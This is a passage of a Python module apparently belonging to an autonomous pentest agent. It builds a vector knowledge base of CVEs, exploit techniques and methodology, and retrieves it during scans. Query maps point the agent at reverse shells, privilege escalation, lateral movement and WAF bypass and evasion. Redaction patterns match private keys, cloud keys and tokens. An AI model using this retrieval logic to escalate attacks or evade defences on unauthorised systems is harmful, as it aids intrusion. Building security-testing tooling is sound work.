"""
RAG (Retrieval-Augmented Generation) System for AgenticScanner.
Uses ChromaDB for vector storage + Ollama nomic-embed-text for embeddings.
Stores CVE data, exploit techniques, scan results for intelligent retrieval.
"""
import json
import logging
import os
import re
import hashlib
import math
import time
from datetime import datetime
from pathlib import Path
from typing import Optional

# On TLS-intercepted / offline networks, sentence-transformers + huggingface_hub otherwise BLOCK
# scan startup for minutes, retrying HEAD requests to huggingface.co with exponential backoff
# (observed: 'SSL: CERTIFICATE_VERIFY_FAILED self-signed certificate in chain' + connection resets).
# Default to offline (cache-only) so the embedder loads instantly from the local cache or fails
# fast — RAG then degrades gracefully instead of hanging every scan. Opt back in with SCANNER_HF_ONLINE=1.
if os.getenv("SCANNER_HF_ONLINE", "").lower() not in ("1", "true", "yes"):
    os.environ.setdefault("HF_HUB_OFFLINE", "1")
    os.environ.setdefault("TRANSFORMERS_OFFLINE", "1")

logger = logging.getLogger(__name__)

# #17: quiet chromadb/posthog telemetry (set before chromadb is imported in initialize())
# so it does not emit an "ignored atexit" traceback on shutdown. Covers non-CLI import paths.
os.environ.setdefault("ANONYMIZED_TELEMETRY", "False")
os.environ.setdefault("CHROMA_TELEMETRY_IMPL", "none")


class RAGSystem:
    """RAG system with ChromaDB vector store and Ollama embeddings."""

    def __init__(
        self,
        persist_dir: Optional[str] = None,
        embedding_model: str = "nomic-embed-text",
        ollama_base_url: str = "http://localhost:11434",
    ):
        # Canonical, cwd-INDEPENDENT location. Anchored at the repo root (this rag.py is an
        # editable install pointing at the main source tree), overridable via RAG_DB_PATH.
        # Was "./rag_db" (relative to cwd) — which silently gave a DIFFERENT knowledge base
        # depending on whether a scan launched from the main checkout or a git worktree.
        if not persist_dir:
            persist_dir = os.getenv("RAG_DB_PATH") or str(Path(__file__).resolve().parents[2] / "rag_db")
        self.persist_dir = Path(persist_dir)
        self.persist_dir.mkdir(parents=True, exist_ok=True)
        self.embedding_model = embedding_model
        self.ollama_base_url = ollama_base_url
        self._client = None
        self._collections = {}
        self._embed_fn = None
        self._initialized = False
        self._init_error = ""
        self._last_error = ""
        self._embedding_name = ""
        self._last_query_count = 0

    def initialize(self):
        """Initialize ChromaDB and embedding function."""
        if self._initialized:
            return
        self._init_error = ""
        try:
            import chromadb
            from chromadb.config import Settings
            
            try:
                self._client = chromadb.PersistentClient(
                    path=str(self.persist_dir),
                    settings=Settings(anonymized_telemetry=False),
                )
            except BaseException as db_err:
                # ChromaDB Rust bindings can panic with a corrupted/locked SQLite DB
                # (pyo3_runtime.PanicException inherits from BaseException). A transient open
                # failure (partial write, an interrupted rag-fetch, a git/worktree op touching
                # the store) must NEVER nuke the whole knowledge base — that silently wiped the
                # entire ingested corpus. MOVE it aside (recoverable) instead of deleting, and
                # log loudly so a re-ingest is obvious.
                backup = self.persist_dir.with_name(
                    self.persist_dir.name + ".corrupt-" + datetime.now().strftime("%Y%m%d_%H%M%S"))
                logger.error(f"[RAG] Could NOT open the knowledge base ({db_err}). Moving it aside to "
                             f"'{backup}' and starting EMPTY — re-ingest your corpus (rag-fetch / rag-ingest). "
                             f"Nothing was deleted; the old store is recoverable at that path.")
                try:
                    if self.persist_dir.exists():
                        self.persist_dir.rename(backup)
                except Exception as mv_err:
                    # Leave the existing data intact rather than deleting it; let RAG degrade to
                    # unavailable (the outer handler sets _initialized=False) — data safety wins.
                    logger.error(f"[RAG] Could not move the corrupt store aside ({mv_err}); leaving it "
                                 f"in place and disabling RAG so no data is lost.")
                    raise
                self.persist_dir.mkdir(parents=True, exist_ok=True)
                self._client = chromadb.PersistentClient(
                    path=str(self.persist_dir),
                    settings=Settings(anonymized_telemetry=False),
                )
            
            # Keep the default aligned with the Ollama-backed local corpus. Collection metadata
            # below prevents silently querying it with vectors from a different embedding model.
            prefer = os.getenv("RAG_EMBEDDER", "ollama").lower().strip()
            if prefer == "ollama":
                self._embed_fn = OllamaEmbeddingFunction(
                    model=self.embedding_model, base_url=self.ollama_base_url)
            elif prefer in ("", "cpu", "sentence-transformers", "sentence_transformers"):
                st = SentenceTransformerEmbeddingFunction()
                if st.is_available():
                    self._embed_fn = st
                    logger.info("[RAG] Using sentence-transformers (all-mpnet-base-v2, CPU) — "
                                "deterministic embedder consistent across ingest + query")
                else:
                    if prefer:
                        raise RuntimeError(
                            "RAG_EMBEDDER requests the CPU sentence-transformers provider, "
                            "but the model is unavailable. Install sentence-transformers and "
                            "make its model cache available, or unset RAG_EMBEDDER to allow "
                            "the Ollama fallback."
                        )
                    logger.warning("[RAG] sentence-transformers unavailable — falling back to Ollama "
                                   "embeddings.")
                    self._embed_fn = OllamaEmbeddingFunction(
                        model=self.embedding_model, base_url=self.ollama_base_url)
            else:
                raise ValueError(
                    f"Unsupported RAG_EMBEDDER '{prefer}'. Use 'cpu' or 'ollama'."
                )

            # Probe with a REALISTIC-length doc (not "test") so a setup that will time out on
            # real documents falls back to the CPU embedder NOW instead of failing every call
            # during the scan (that was the "[RAG] Embedding error: timed out" spam).
            try:
                probe = ("SQL injection is a web vulnerability where untrusted input reaches a "
                         "database query, enabling data exfiltration or auth bypass. ") * 4
                test_result = self._embed_fn([probe])
                self._validate_embeddings(test_result, expected_count=1)
            except Exception as primary_error:
                logger.info("[RAG] Primary embedder unavailable/slow — trying sentence-transformers (CPU) fallback...")
                fallback = SentenceTransformerEmbeddingFunction()
                if not isinstance(self._embed_fn, SentenceTransformerEmbeddingFunction) and fallback.is_available():
                    try:
                        self._validate_embeddings(fallback([probe]), expected_count=1)
                    except Exception as fallback_error:
                        raise RuntimeError(
                            f"Embedding probe failed for the configured provider "
                            f"({primary_error}) and CPU fallback ({fallback_error})."
                        ) from fallback_error
                    self._embed_fn = fallback
                    logger.info("[RAG] Using sentence-transformers (all-mpnet-base-v2, CPU) for embeddings")
                else:
                    raise RuntimeError(
                        f"Embedding provider is unavailable or returned invalid vectors: {primary_error}"
                    ) from primary_error

            self._embedding_name = self._embedder_name(self._embed_fn)
            
            # Initialize collections
            collection_specs = {
                "cve": ("cve_knowledge", "CVE and vulnerability knowledge base"),
                "exploits": ("exploit_techniques", "Exploit techniques and payloads"),
                "scan_results": ("scan_results", "Past scan results and findings"),
                "tools": ("tool_knowledge", "Tool usage patterns and tips"),
                "methodology": ("methodology", "Ingested pentest methodology / writeups / advisories"),
            }
            for key, (name, description) in collection_specs.items():
                collection = self._client.get_or_create_collection(
                    name=name,
                    embedding_function=self._embed_fn,
                    metadata={"description": description, "rag_embedding": self._embedding_name},
                )
                metadata = collection.metadata or {}
                stored_embedder = metadata.get("rag_embedding")
                if stored_embedder and stored_embedder != self._embedding_name:
                    raise RuntimeError(
                        f"RAG collection '{name}' was created with embedder '{stored_embedder}', "
                        f"but the selected embedder is '{self._embedding_name}'. Use the original "
                        "RAG_EMBEDDER or rebuild this collection with a deliberate re-index."
                    )
                if not stored_embedder:
                    # Existing stores predate embedder metadata. Preserve their metadata and mark
                    # them for future consistency checks; never silently mix providers afterward.
                    collection.modify(metadata={**metadata, "rag_embedding": self._embedding_name})
                self._collections[key] = collection

            self._initialized = True
            self._last_error = ""
            logger.info(f"[RAG] Initialized with {len(self._collections)} collections at {self.persist_dir}")
        except ImportError:
            self._init_error = "chromadb is not installed. Install the project dependencies to enable RAG."
            self._last_error = self._init_error
            logger.warning("[RAG] %s", self._init_error)
        except BaseException as e:
            self._init_error = f"{type(e).__name__}: {e}"
            self._last_error = self._init_error
            self._collections = {}
            logger.error(f"[RAG] Init error: {e}")

    @staticmethod
    def _embedder_name(embedder) -> str:
        name = getattr(embedder, "name", None)
        if callable(name):
            return str(name())
        return type(embedder).__name__

    @staticmethod
    def _validate_embeddings(embeddings, expected_count: int = 1) -> int:
        if not isinstance(embeddings, (list, tuple)) or len(embeddings) != expected_count:
            raise ValueError("Embedding provider returned an invalid number of vectors.")
        dimensions = set()
        for vector in embeddings:
            if not isinstance(vector, (list, tuple)) or not vector:
                raise ValueError("Embedding provider returned an empty vector.")
            dimensions.add(len(vector))
            if all(float(value) == 0.0 for value in vector):
                raise ValueError("Embedding provider returned a zero vector.")
            if not all(math.isfinite(float(value)) for value in vector):
                raise ValueError("Embedding provider returned non-finite values.")
        if len(dimensions) != 1:
            raise ValueError("Embedding provider returned vectors with inconsistent dimensions.")
        return next(iter(dimensions))

    def add_cve_knowledge(self, cve_id: str, description: str, affected: str, 
                          severity: str, exploit_available: bool = False,
                          references: list[str] = None):
        """Add CVE knowledge to the database."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return
        
        doc_id = f"cve_{cve_id}"
        text = f"CVE: {cve_id}\nSeverity: {severity}\nAffected: {affected}\n{description}"
        if exploit_available:
            text += "\nExploit: Available"
        text = self._redact_sensitive(text)
        
        self._collections["cve"].upsert(
            ids=[doc_id],
            documents=[text],
            metadatas=[self._safe_metadata({
                "cve_id": cve_id,
                "severity": severity,
                "affected": affected,
                "exploit_available": str(exploit_available),
                "added": datetime.now().isoformat(),
            })],
        )

    def add_exploit_technique(self, category: str, technique: str, 
                              payload: str = "", tool: str = "",
                              success_rate: float = 0.0):
        """Add exploit technique to the database."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return
        
        doc_id = f"exploit_{hashlib.md5(f'{category}_{technique}'.encode()).hexdigest()[:12]}"
        text = f"Category: {category}\nTechnique: {technique}"
        if payload:
            text += f"\nPayload: {payload}"
        if tool:
            text += f"\nTool: {tool}"
        text = self._redact_sensitive(text)
        
        self._collections["exploits"].upsert(
            ids=[doc_id],
            documents=[text],
            metadatas=[self._safe_metadata({
                "category": category,
                "tool": tool,
                "success_rate": str(success_rate),
                "added": datetime.now().isoformat(),
            })],
        )

    def add_scan_result(self, target: str, finding: dict, context: str = ""):
        """Add a scan finding to the database for future reference."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return
        
        _title = finding.get("title", "")
        stable_fields = "|".join(str(finding.get(key, "")) for key in
                                 ("category", "title", "url", "param", "evidence"))
        _raw_id = f"{target}|{stable_fields}"
        doc_id = f"scan_{hashlib.sha256(_raw_id.encode('utf-8', 'replace')).hexdigest()[:20]}"
        text = (
            f"Target: {target}\n"
            f"Finding: [{finding.get('severity', 'info')}] {finding.get('title', '')}\n"
            f"Category: {finding.get('category', '')}\n"
            f"Description: {finding.get('description', '')}\n"
        )
        if context:
            text += f"Context: {context}\n"
        text = self._redact_sensitive(text)
        
        self._collections["scan_results"].upsert(
            ids=[doc_id],
            documents=[text],
            metadatas=[{
                "target": self._redact_sensitive(target)[:200],
                "severity": finding.get("severity", "info"),
                "category": self._redact_sensitive(str(finding.get("category", "")))[:100],
                "added": datetime.now().isoformat(),
            }],
        )

    def add_tool_knowledge(self, tool_name: str, usage_pattern: str, 
                           tips: str = "", common_errors: str = ""):
        """Add tool usage knowledge."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return
        
        doc_id = f"tool_{tool_name}_{hashlib.md5(usage_pattern.encode()).hexdigest()[:8]}"
        text = f"Tool: {tool_name}\nUsage: {usage_pattern}"
        if tips:
            text += f"\nTips: {tips}"
        if common_errors:
            text += f"\nCommon Errors: {common_errors}"
        text = self._redact_sensitive(text)
        
        self._collections["tools"].upsert(
            ids=[doc_id],
            documents=[text],
            metadatas=[self._safe_metadata({
                "tool": tool_name,
                "added": datetime.now().isoformat(),
            })],
        )

    # ── external knowledge ingestion (grow the KB beyond the hardcoded seed) ─────────────────
    @staticmethod
    def _chunk_text(text: str, size: int = 900, overlap: int = 120) -> list[str]:
        text = re.sub(r"\s+", " ", text or "").strip()
        if size < 1:
            raise ValueError("Chunk size must be positive.")
        overlap = max(0, min(overlap, size - 1))
        out, i = [], 0
        while i < len(text):
            out.append(text[i:i + size])
            i += max(1, size - overlap)
        return [c for c in out if len(c) > 40]

    @staticmethod
    def _html_to_text(raw: str) -> str:
        import html as _h
        raw = re.sub(r"(?is)<(script|style)[^>]*>.*?</\1>", " ", raw or "")
        raw = re.sub(r"(?s)<[^>]+>", " ", raw)
        return _h.unescape(raw)

    @staticmethod
    def _redact_sensitive(text: str) -> str:
        """Remove common credential/token forms before source text is embedded."""
        text = text or ""
        patterns = (
            (r"-----BEGIN (?:RSA |EC |OPENSSH |DSA )?PRIVATE KEY-----.*?-----END "
             r"(?:RSA |EC |OPENSSH |DSA )?PRIVATE KEY-----", "[REDACTED PRIVATE KEY]"),
            (r"(?i)\bBearer\s+[A-Za-z0-9._~+/=-]{12,}", "Bearer [REDACTED]"),
            (r"\bAKIA[0-9A-Z]{16}\b", "[REDACTED AWS KEY]"),
            (r"\bgh[pousr]_[A-Za-z0-9]{20,}\b", "[REDACTED TOKEN]"),
            (r"\bxox[baprs]-[A-Za-z0-9-]{10,}\b", "[REDACTED TOKEN]"),
            (r"\beyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\b",
             "[REDACTED JWT]"),
            (r"(?i)\b(password|passwd|secret|api[_-]?key|access[_-]?token|refresh[_-]?token)"
             r"(\s*[=:]\s*)(['\"]?)[^\s,;}'\"]{4,}\3", r"\1\2[REDACTED]"),
        )
        for pattern, replacement in patterns:
            text = re.sub(pattern, replacement, text, flags=re.S if "PRIVATE KEY" in pattern else 0)
        return text

    @staticmethod
    def _safe_metadata(metadata: Optional[dict]) -> dict:
        safe = {}
        if not isinstance(metadata, dict):
            return safe
        for key, value in metadata.items():
            if not isinstance(key, str) or not re.fullmatch(r"[A-Za-z0-9_.-]{1,64}", key):
                continue
            if isinstance(value, str):
                if re.search(r"(?i)(?:authorization|cookie)", key):
                    safe[key] = "*" * 6
                elif re.search(
                    r"(?i)(?:password|passwd|secret|api[_-]?key|access[_-]?token|refresh[_-]?token)",
                    key,
                ):
                    safe[key] = "[REDACTED]"
                else:
                    safe[key] = RAGSystem._redact_sensitive(value[:500])
            elif isinstance(value, (int, bool)):
                safe[key] = value
            elif isinstance(value, float) and math.isfinite(value):
                safe[key] = value
        return safe

    def _document_chunk_ids(self, collection, document_id: str) -> list[str]:
        try:
            existing = collection.get(where={"document_id": document_id}, include=["metadatas"])
            return existing.get("ids", []) if existing else []
        except Exception as e:
            logger.warning("[RAG] Could not inspect previous document chunks (%s): %s",
                           document_id, e)
            raise

    def ingest_document(self, text: str, source: str = "manual", title: str = "",
                        collection: str = "methodology", metadata: dict = None,
                        skip_existing: bool = True) -> int:
        """Chunk + embed arbitrary knowledge (pentest methodology, PortSwigger/OSCP notes, advisories,
        exploit writeups) into RAG so the agent retrieves it during scans. Returns #chunks stored.
        This is the path to GROW the knowledge base beyond the small hardcoded seed.
        With skip_existing (default), a source already ingested is NOT re-embedded — so re-running a
        bulk ingest is resumable and cheap (only new files are embedded); ids are content-derived so
        nothing ever duplicates."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return 0
        if not isinstance(text, str):
            raise TypeError("RAG document content must be text.")
        self._last_error = ""
        coll = self._collections.get(collection)
        if coll is None:
            coll = self._client.get_or_create_collection(
                name=collection, embedding_function=self._embed_fn,
                metadata={"description": "ingested knowledge"})
            self._collections[collection] = coll
        text = self._redact_sensitive(text)
        chunks = self._chunk_text(text)
        if not chunks:
            return 0
        source = self._redact_sensitive(str(source or "manual"))[:200]
        title = self._redact_sensitive(str(title or Path(source).name or source))[:120]
        page = (metadata or {}).get("page", "")
        document_id = hashlib.sha256(
            f"{source}|{title}|{page}".encode("utf-8", "replace")
        ).hexdigest()[:24]
        content_hash = hashlib.sha256(text.encode("utf-8", "replace")).hexdigest()
        base = document_id[:12]
        existing = coll.get(where={"document_id": document_id}, include=["metadatas"])
        existing_ids = existing.get("ids", []) if existing else []
        metadatas = existing.get("metadatas", []) if existing else []
        # Skip only if the stored version has the same content; changed sources are replaced,
        # rather than silently retaining stale chunks under the old stable IDs.
        stored_chunks = {
            (metadata or {}).get("chunk")
            for metadata in metadatas
        }
        if skip_existing and len(existing_ids) == len(chunks) and stored_chunks == set(range(len(chunks))) and all(
                (metadata or {}).get("content_sha256") == content_hash for metadata in metadatas):
            return 0
        ids = [f"doc_{base}_{i}" for i in range(len(chunks))]
        common_metadata = {
            "source": source[:200],
            "title": title[:120],
            "document_id": document_id,
            "content_sha256": content_hash,
        }
        custom_metadata = self._safe_metadata(metadata)
        for reserved in common_metadata:
            custom_metadata.pop(reserved, None)
        common_metadata.update(custom_metadata)
        metas = [{**common_metadata, "chunk": i} for i in range(len(chunks))]
        # upsert in modest batches so a huge document doesn't blow the embedder call
        for s in range(0, len(chunks), 64):
            coll.upsert(ids=ids[s:s + 64], documents=chunks[s:s + 64], metadatas=metas[s:s + 64])
        current_ids = set(ids)
        obsolete_ids = [item_id for item_id in existing_ids if item_id not in current_ids]
        if obsolete_ids:
            coll.delete(ids=obsolete_ids)
        logger.info(f"[RAG] ingested {len(chunks)} chunks from {source[:80]} into '{collection}'")
        return len(chunks)

    def ingest_path(self, path: str, collection: str = "methodology") -> int:
        """Ingest a supported text/PDF file, or supported files below a directory."""
        p = Path(path)
        if p.is_dir():
            total = 0
            for f in sorted(p.rglob("*")):
                if f.is_file() and f.suffix.lower() in (
                        ".md", ".txt", ".html", ".htm", ".json", ".rst", ".pdf"):
                    total += self.ingest_path(str(f), collection)
            return total
        if p.suffix.lower() == ".pdf":
            return self._ingest_pdf(p, collection)
        try:
            raw = p.read_text(encoding="utf-8", errors="replace")
        except Exception as e:
            logger.warning(f"[RAG] cannot read {path}: {e}")
            self._last_error = f"Cannot read '{path}': {e}"
            return 0
        if p.suffix.lower() in (".html", ".htm"):
            raw = self._html_to_text(raw)
        return self.ingest_document(raw, source=str(p), title=p.stem, collection=collection)

    def _ingest_pdf(self, path: Path, collection: str) -> int:
        """Extract text page-by-page so retrieved PDF chunks retain page citations."""
        try:
            from pypdf import PdfReader
        except ImportError:
            self._last_error = "PDF ingestion requires pypdf. Install the project dependencies."
            logger.error("[RAG] %s", self._last_error)
            return 0
        try:
            reader = PdfReader(str(path))
            total = 0
            nonempty_pages = 0
            current_page_ids = set()
            source = self._redact_sensitive(str(path))[:200]
            title = self._redact_sensitive(path.stem)[:120]
            for page_number, page in enumerate(reader.pages, start=1):
                text = page.extract_text() or ""
                if len(text.strip()) <= 40:
                    continue
                nonempty_pages += 1
                page_document_id = hashlib.sha256(
                    f"{source}|{title}|{page_number}".encode("utf-8", "replace")
                ).hexdigest()[:24]
                current_page_ids.add(page_document_id)
                total += self.ingest_document(
                    text,
                    source=source,
                    title=title,
                    collection=collection,
                    metadata={"page": page_number, "format": "pdf"},
                )
            # Remove chunks for pages that no longer exist (or became image-only) after a PDF update.
            if self._initialized and collection in self._collections:
                coll = self._collections[collection]
                try:
                    old = coll.get(where={"source": source}, include=["metadatas"])
                    stale = [
                        item_id for item_id, item_meta in zip(old.get("ids", []), old.get("metadatas", []))
                        if (item_meta or {}).get("format") == "pdf"
                        and (item_meta or {}).get("document_id") not in current_page_ids
                    ]
                    if stale:
                        coll.delete(ids=stale)
                except Exception as e:
                    self._last_error = f"Could not remove stale PDF page chunks: {e}"
                    logger.warning("[RAG] %s", self._last_error)
            if not nonempty_pages:
                self._last_error = (
                    f"No extractable text found in PDF '{path}'. It may be image-only; OCR is not enabled."
                )
                logger.warning("[RAG] %s", self._last_error)
            else:
                self._last_error = ""
            return total
        except Exception as e:
            self._last_error = f"Could not extract PDF '{path}': {type(e).__name__}: {e}"
            logger.error("[RAG] %s", self._last_error)
            return 0

    def ingest_url(self, url: str, collection: str = "methodology") -> int:
        """Fetch a URL, strip HTML, and ingest its text into RAG."""
        try:
            import httpx
            r = httpx.get(url, timeout=25, follow_redirects=True,
                          headers={"User-Agent": "Mozilla/5.0 (AgenticScanner RAG ingest)"})
            r.raise_for_status()
            raw = r.text
        except Exception as e:
            logger.warning(f"[RAG] ingest_url failed for {url}: {e}")
            self._last_error = f"Could not fetch '{url}': {type(e).__name__}: {e}"
            return 0
        return self.ingest_document(self._html_to_text(raw), source=url, title=url, collection=collection)

    def query(self, question: str, collection: str = "cve", n_results: int = 5) -> list[dict]:
        """Query a collection for relevant knowledge.
        
        Args:
            question: Natural language query
            collection: Which collection to search (cve, exploits, scan_results, tools)
            n_results: Number of results to return
        
        Returns:
            List of relevant documents with metadata
        """
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return []
        if not isinstance(question, str) or not question.strip():
            return []
        if collection not in self._collections:
            return []
        try:
            n_results = max(1, min(int(n_results), 20))
        except (TypeError, ValueError, OverflowError):
            n_results = 5

        # Querying an EMPTY collection throws a chroma "hnsw segment reader: Nothing found on disk"
        # error — skip it quietly (common early in a scan before cve/exploits/tools are seeded).
        try:
            if self._collections[collection].count() == 0:
                self._last_error = ""
                self._last_query_count = 0
                return []
        except Exception as e:
            self._last_error = f"Cannot inspect RAG collection '{collection}': {e}"
            logger.error("[RAG] %s", self._last_error)
            return []

        try:
            results = self._collections[collection].query(
                query_texts=[question.strip()[:4000]],
                n_results=n_results,
            )
            
            docs = []
            if results and results.get("documents") and results["documents"][0]:
                documents = results["documents"][0]
                metadatas = (results.get("metadatas") or [[]])[0]
                distances = (results.get("distances") or [[]])[0]
                for i, doc in enumerate(documents):
                    entry = {
                        "text": doc,
                        "metadata": metadatas[i] if i < len(metadatas) and metadatas[i] else {},
                        "distance": distances[i] if i < len(distances) else None,
                    }
                    docs.append(entry)
            self._last_error = ""
            self._last_query_count = len(docs)
            return docs
        except Exception as e:
            self._last_error = f"Query failed for collection '{collection}': {type(e).__name__}: {e}"
            logger.error("[RAG] %s", self._last_error)
            self._last_query_count = 0
            return []

    def query_all(self, question: str, n_results: int = 3) -> dict[str, list[dict]]:
        """Query all collections for relevant knowledge."""
        results = {}
        for name in self._collections:
            docs = self.query(question, collection=name, n_results=n_results)
            if docs:
                results[name] = docs
        return results

    # vuln category (often a terse acronym) -> a descriptive query that embeds well against the corpus
    _CAT_QUERY = {
        "sqli": "SQL injection exploitation dump database union blind",
        "xss": "cross-site scripting XSS payload context breakout exploitation",
        "ssrf": "server-side request forgery SSRF cloud metadata internal exploitation",
        "xxe": "XML external entity XXE injection file read out-of-band exploitation",
        "ssti": "server-side template injection SSTI Jinja FreeMarker RCE exploitation",
        "rce": "remote code execution reverse shell command injection exploitation",
        "command_injection": "OS command injection reverse shell separators exploitation",
        "lfi": "local file inclusion path traversal log poisoning php filter exploitation",
        "path_traversal": "directory path traversal file read exploitation",
        "idor": "insecure direct object reference broken access control exploitation",
        "auth": "authentication bypass password reset session exploitation",
        "jwt": "JWT attack alg none weak HMAC secret jku kid forgery",
        "deserialization": "insecure deserialization gadget chain ysoserial phpggc ViewState RCE",
        "host_header_injection": "host header injection password reset web cache poisoning",
        "web_cache_poisoning": "web cache poisoning unkeyed header reflection exploitation",
        "http_parameter_pollution": "HTTP parameter pollution filter bypass",
        "xml_injection": "XML injection markup exploitation",
        "crlf": "CRLF HTTP response header injection exploitation",
        "open_redirect": "open redirect bypass exploitation",
        "ldap_injection": "LDAP injection filter exploitation",
        "xpath_injection": "XPath injection exploitation",
        "ssi": "server-side includes SSI injection exploitation",
        "mail_header_injection": "email SMTP header injection exploitation",
        "vulnerable_library": "vulnerable JavaScript library known CVE exploitation",
    }

    # phase -> a methodology query that matches what the agent should be doing in that phase
    _PHASE_QUERY = {
        "recon": "reconnaissance enumeration methodology open ports services",
        "discovery": "content discovery hidden endpoints attack surface enumeration",
        "exploitation": "exploitation technique payload proof of impact",
        "post_exploit": "privilege escalation post exploitation pivoting active directory lateral movement",
        "post-exploit": "privilege escalation post exploitation pivoting active directory lateral movement",
        "reporting": "",
    }

    def retrieve(self, *, phase: str = "", findings=None, technologies=None, action: str = "",
                 last_error: str = "", target: str = "", extra: str = "",
                 budget_chars: int = 1600) -> str:
        """The unified, MULTI-SCENARIO retrieval used during a scan. It assembles prioritized queries
        from every signal available — the confirmed findings (what to exploit next), the current
        phase (recon/exploit/post-exploit methodology), the detected tech stack (CVEs + techniques),
        the tool being used (tips / output interpretation), an error/WAF condition (bypass/evasion),
        past scans, plus any free-text `extra` — runs them across all collections, de-duplicates,
        ranks by relevance (embedding distance) boosted by scenario priority, and returns a block
        capped at `budget_chars` so it NEVER floods the prompt regardless of corpus size."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return ""
        try:
            budget_chars = max(0, min(int(budget_chars), 12000))
        except (TypeError, ValueError, OverflowError):
            budget_chars = 1600
        if budget_chars == 0:
            return ""
        findings = findings or []
        technologies = technologies or []
        plans = []  # (query, collection, priority_weight)

        # 1) finding-driven (highest value): each distinct confirmed vuln class -> how to exploit it
        seen_cat = set()
        for f in list(findings)[-8:]:
            cat = (getattr(f, "category", None) or (f.get("category", "") if isinstance(f, dict) else "")).lower()
            if cat and cat not in seen_cat:
                seen_cat.add(cat)
                q = self._CAT_QUERY.get(cat, f"{cat} exploitation technique bypass")
                plans.append((q, "methodology", 3.0))
                plans.append((q, "exploits", 2.5))
        # 2) phase-driven methodology
        pq = self._PHASE_QUERY.get((phase or "").lower(), "")
        if pq:
            plans.append((pq, "methodology", 2.0))
        # 3) tech-stack-driven CVEs + techniques
        for t in technologies[:5]:
            plans.append((f"vulnerability exploit {t}", "cve", 2.0))
            plans.append((f"attack technique {t}", "methodology", 1.0))
        # 4) tool/action-driven: how to use it / interpret its output
        if action:
            plans.append((f"{action} usage tips flags output interpretation", "tools", 1.5))
            plans.append((f"{action} technique", "methodology", 1.0))
        # 5) error / WAF / stuck-driven: bypass + evasion knowledge
        le = (last_error or "").lower()
        if any(k in le for k in ("waf", "block", "403", "forbidden", "filter", "denied", "captcha", "rate limit")):
            plans.append(("WAF filter bypass evasion encoding obfuscation payload", "methodology", 2.5))
        # 6) free-text extra (caller-supplied focus)
        if extra:
            plans.append((extra, "methodology", 2.0))
            plans.append((extra, "exploits", 1.5))
        # 7) past scans for this target
        if target:
            plans.append((f"scan findings {target}", "scan_results", 1.0))

        hits, seen_txt = [], set()
        for q, coll, w in plans:
            for r in self.query(q, collection=coll, n_results=3):
                distance = r.get("distance")
                try:
                    distance = float(distance)
                except (TypeError, ValueError, OverflowError):
                    continue
                if not math.isfinite(distance) or distance > 1.5:
                    continue
                text = r.get("text") or ""
                key = text[:90]
                if key in seen_txt:
                    continue
                seen_txt.add(key)
                # relevance = distance minus a priority boost (lower is better)
                hits.append((distance - 0.18 * w, coll, text, r.get("metadata") or {}))
        hits.sort(key=lambda x: x[0])

        out, used = [], 0
        for _score, coll, txt, metadata in hits:
            snip = " ".join((txt or "").split())[:280]
            source = metadata.get("title") or metadata.get("source") or coll
            page = metadata.get("page")
            citation = Path(str(source).replace("\\", "/")).name
            if page:
                citation += f", p. {page}"
            line = f"  [{coll}: {citation}] {snip}"
            if used + len(line) > budget_chars:
                break
            out.append(line)
            used += len(line)
        return ("RAG KNOWLEDGE (retrieved for this scan context):\n" + "\n".join(out)) if out else ""

    def retrieve_for(self, topic: str, n: int = 4, budget_chars: int = 1000,
                     collections=("methodology", "exploits")) -> str:
        """Targeted single-topic retrieval (for the exploit-writer, the supervisor, a specific
        question). Returns the most relevant snippets across the given collections, deduped + capped."""
        if not self._initialized:
            self.initialize()
        if not self._initialized or not topic:
            return ""
        # expand a leading vuln-category acronym (e.g. "ssti ...") so it embeds against the corpus
        first = topic.split()[0].lower() if topic.split() else ""
        if first in self._CAT_QUERY:
            topic = self._CAT_QUERY[first] + " " + topic
        hits, seen = [], set()
        for coll in collections:
            for r in self.query(topic, collection=coll, n_results=n):
                distance = r.get("distance")
                try:
                    distance = float(distance)
                except (TypeError, ValueError, OverflowError):
                    continue
                if not math.isfinite(distance) or distance > 1.6:
                    continue
                text = r.get("text") or ""
                k = text[:90]
                if k in seen:
                    continue
                seen.add(k)
                hits.append((distance, text, r.get("metadata") or {}))
        hits.sort(key=lambda x: x[0])
        out, used = [], 0
        for _d, txt, metadata in hits:
            s = " ".join((txt or "").split())[:320]
            source = metadata.get("title") or metadata.get("source") or "knowledge"
            page = metadata.get("page")
            citation = Path(str(source).replace("\\", "/")).name
            if page:
                citation += f", p. {page}"
            line = f"- [{citation}] {s}"
            if used + len(line) > budget_chars:
                break
            out.append(line)
            used += len(line)
        return "\n".join(out)

    def get_context_for_target(self, target: str, technologies: list[str]) -> str:
        """Backward-compatible wrapper — delegates to the unified multi-scenario retrieve()."""
        return self.retrieve(technologies=technologies, target=target)

    def learn_from_scan(self, target: str, findings: list[dict], 
                        technologies: list[str], successful_tools: list[str]):
        """Auto-learn from completed scan results (P10)."""
        if not self._initialized:
            self.initialize()
        if not self._initialized:
            return
        
        # Store each finding
        for finding in findings:
            self.add_scan_result(target, finding)
        
        # Store successful tool patterns
        for tool in successful_tools:
            self.add_tool_knowledge(
                tool_name=tool,
                usage_pattern=f"Successfully used on {target} with tech stack: {', '.join(technologies[:3])}",
                tips=f"Found {len(findings)} vulnerabilities",
            )
        
        # Map techs to vulns for future reference
        for tech in technologies:
            for finding in findings:
                self.add_exploit_technique(
                    category=finding.get("category", "unknown"),
                    technique=f"{tech} → {finding.get('title', '')}",
                    tool=finding.get("tool_used", ""),
                    success_rate=1.0,
                )
        
        logger.info(f"[RAG] Learned from scan: {len(findings)} findings, "
                    f"{len(technologies)} techs, {len(successful_tools)} tools")

    def ingest_scan_report(self, path: str) -> int:
        """Ingest a JSON scan report as a sanitized, searchable scan summary."""
        self._last_error = ""
        try:
            report_path = Path(path)
            data = json.loads(report_path.read_text(encoding="utf-8", errors="replace"))
            if not isinstance(data, dict):
                raise ValueError("scan report root must be a JSON object")
        except Exception as e:
            self._last_error = f"Cannot read scan report '{path}': {type(e).__name__}: {e}"
            logger.error("[RAG] %s", self._last_error)
            return 0

        target = str(data.get("target") or data.get("url") or data.get("seed") or "unknown target")
        findings = data.get("findings")
        if not isinstance(findings, list):
            findings = data.get("vulnerabilities")
